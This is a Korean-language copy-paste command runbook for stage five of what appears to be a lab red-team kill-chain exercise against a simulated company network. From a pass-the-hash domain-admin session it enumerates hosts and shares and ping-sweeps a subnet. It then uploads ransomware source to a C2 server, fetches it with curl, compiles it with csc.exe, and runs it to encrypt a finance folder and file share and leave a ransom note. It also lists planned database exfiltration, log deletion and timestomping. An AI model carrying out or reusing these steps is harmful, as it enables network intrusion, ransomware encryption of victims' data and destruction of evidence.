# Stage 5 — 복붙 명령어 모음

> 3단계 PtH DA cmd 세션이 살아 있어야 한다. SKY-PC01에서 실행.

---

## 1. 타겟 탐색 (PtH cmd)

### 1-1. 업무 PC 로컬 탐색

```
dir C:\Users\Public\Documents\
```

> `결산` 폴더 발견.

```
dir C:\Users\Public\Documents\결산\
```

### 1-2. DC 공유 탐색

```
net view \\SKY-DC01
```

> `Finance` 공유 발견 (4단계에서 이미 오염됨).

### 1-3. 서버망 호스트 스캔 + 파일 서버 발견

```
for /L %i in (1,1,50) do @ping -n 1 -w 100 10.20.30.%i >nul && echo 10.20.30.%i alive
```

> `10.20.30.40` 응답 발견.

```
net view \\10.20.30.40
```

> `Finance`, `Downloads` 공유 확인.

```
dir \\10.20.30.40\Finance\
```

---

## 2. SKYLOCK 랜섬웨어 실행 (A5-05)

> XOR 암호화 (키 `0x5B`, D-56) + 확장자 `.SKYLOCK` 변경 + 랜섬노트 생성.
> 대상: `C:\Users\Public\Documents\결산` + `\\10.20.30.40\Finance` (SKY-FS01).
> C# exe를 타겟에서 컴파일·실행하는 방식.

### 2-1. C2에 소스 업로드 (Kali)

```
scp -i ~/.ssh/id_ed25519 ~/skylogis-killchain/stage5-exfil-skylock/skylock.cs ubuntu@43.201.74.223:/tmp/
```

### 2-2. PtH cmd에서 다운로드 + 컴파일 + 실행

다운로드:

```
curl http://10.30.10.20:8080/skylock.cs -o %TEMP%\skylock.cs
```

컴파일:

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:%TEMP%\skylock.exe %TEMP%\skylock.cs
```

실행:

```
%TEMP%\skylock.exe
```

> ASCII 배너 출력 → 각 파일 암호화 로그 → 랜섬노트 생성 → 완료 카운트.

### 2-3. 확인

```
dir C:\Users\Public\Documents\결산\
dir \\10.20.30.40\Finance\
```

> 전체 파일이 `.SKYLOCK` 확장자로 변경 + `README_SKYLOCK.txt` 존재 확인.

### 원복 (필요시)

XOR은 같은 키로 다시 돌리면 복호화:

```powershell
.\05-restore-extensions.ps1
```

또는 VM 스냅샷 복원.

---

## 완료 확인

- [ ] A5-01~04 DB 유출 — 별도 세션에서 수행 (예약작업 + mysql 클라이언트 설치 필요)
- [x] A5-05 SKYLOCK 랜섬웨어 모사: 로컬 결산 폴더 + 파일 서버 Finance 공유
- [ ] A5-06 이벤트 로그 삭제 — 생략 (포렌식 증거 보존 우선)
- [ ] A5-07 MFT 타임스톰핑 — 생략 (포렌식 증거 보존 우선)

---

## 참고: SKY-FS01 호스트명

`\\SKY-FS01\Finance`는 DNS 미등록으로 접근 불가. IP `\\10.20.30.40\Finance` 사용.
